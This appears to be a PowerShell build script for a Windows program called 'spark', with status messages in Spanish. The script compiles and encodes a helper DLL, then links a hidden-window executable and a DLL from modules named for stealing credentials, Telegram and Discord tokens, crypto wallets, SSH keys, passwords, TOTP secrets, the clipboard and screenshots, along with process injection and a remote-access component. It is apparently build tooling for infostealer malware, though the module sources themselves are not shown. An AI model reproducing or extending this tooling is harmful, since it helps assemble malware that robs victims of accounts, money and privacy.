$ErrorActionPreference = "Stop"
$root = Split-Path -Parent $MyInvocation.MyCommand.Path
Set-Location $root
New-Item -ItemType Directory -Path "$root\build" -Force | Out-Null
$cl = Get-Command cl -ErrorAction SilentlyContinue
$vcbat = "C:\Program Files\Microsoft Visual Studio\2022\Community\VC\Auxiliary\Build\vcvars64.bat"
if (Test-Path $vcbat) {
  cmd /c "`"$vcbat`" >nul && cd /d `"$root`" && cl /nologo /LD /O1 /guard:cf /EHsc /std:c++17 /Isrc src\abdec\abdec.cpp /Fo:build\ /Fe:build\abdec.dll /link ole32.lib oleaut32.lib advapi32.lib /IMPLIB:build\abdec.lib"
} elseif ($cl) {
  cmd /c 'cl /nologo /LD /O1 /guard:cf /EHsc /std:c++17 /Isrc src\abdec\abdec.cpp /Fo:build\ /Fe:build\abdec.dll /link ole32.lib oleaut32.lib advapi32.lib /IMPLIB:build\abdec.lib'
} else {
  Write-Host "sin MSVC: compilando abdec.dll con g++"
  & g++ -O2 -std=c++17 -shared -s -static -o build/abdec.dll src/abdec/abdec.cpp -lole32 -loleaut32 -ladvapi32
  if ($LASTEXITCODE -ne 0) { throw "fallo compilando abdec.dll con g++" }
}
& powershell -NoProfile -ExecutionPolicy Bypass -File "$root\tools\enc_abdec.ps1" `
  -In "$root\build\abdec.dll" -Out "$root\build\abdec_blob.cpp"
$common = @(
  "src/utils/str.cpp", "src/utils/url.cpp", "src/utils/crypto.cpp",
  "src/net/http.cpp", "src/net/multipart.cpp",
  "src/modules/sysinfo.cpp", "src/modules/geo.cpp", "src/modules/clipboard.cpp",
  "src/modules/screenshot.cpp", "src/modules/minidb.cpp",   "src/modules/minijson.cpp",
  "src/modules/package.cpp",
  "src/modules/appbound.cpp", "src/modules/inject.cpp", "src/modules/fhandle.cpp", "src/modules/browser.cpp", "src/modules/gecko.cpp", "src/modules/report.cpp",
  "src/modules/dtoken.cpp",
  "src/modules/tgsteal.cpp", "src/modules/telegram.cpp", "src/modules/discord.cpp",
  "src/modules/ssh.cpp", "src/modules/crypto.cpp", "src/modules/exodus.cpp", "src/modules/gaming.cpp",
  "src/modules/wifi.cpp", "src/modules/vpn.cpp", "src/modules/mail.cpp", "src/modules/passman.cpp", "src/modules/totp.cpp", "src/modules/corp.cpp", "src/modules/files.cpp", "src/modules/stealpass.cpp", "src/modules/rat.cpp",
  "build/abdec_blob.cpp"
)
$libs = "-lwinhttp", "-lgdiplus", "-lgdi32", "-luser32", "-ladvapi32", "-lws2_32", "-liphlpapi", "-lole32", "-loleaut32", "-lcrypt32", "-lbcrypt", "-lrstrtmgr", "-lpsapi"
$exeSrc = @("src/main.cpp") + $common
$dllSrc = @("src/dllmain.cpp", "src/sparkdll.def") + $common
& g++ -O2 -std=c++17 -DUNICODE -D_UNICODE -mwindows -o build/spark.exe `
  $exeSrc $libs `
  -static -static-libstdc++ -static-libgcc -s
& g++ -O2 -std=c++17 -DUNICODE -D_UNICODE -shared -o build/spark.dll `
  $dllSrc $libs `
  -static -static-libstdc++ -static-libgcc -s
Get-Item "$root\build\spark.exe","$root\build\spark.dll","$root\build\abdec.dll" | Select-Object FullName, Length
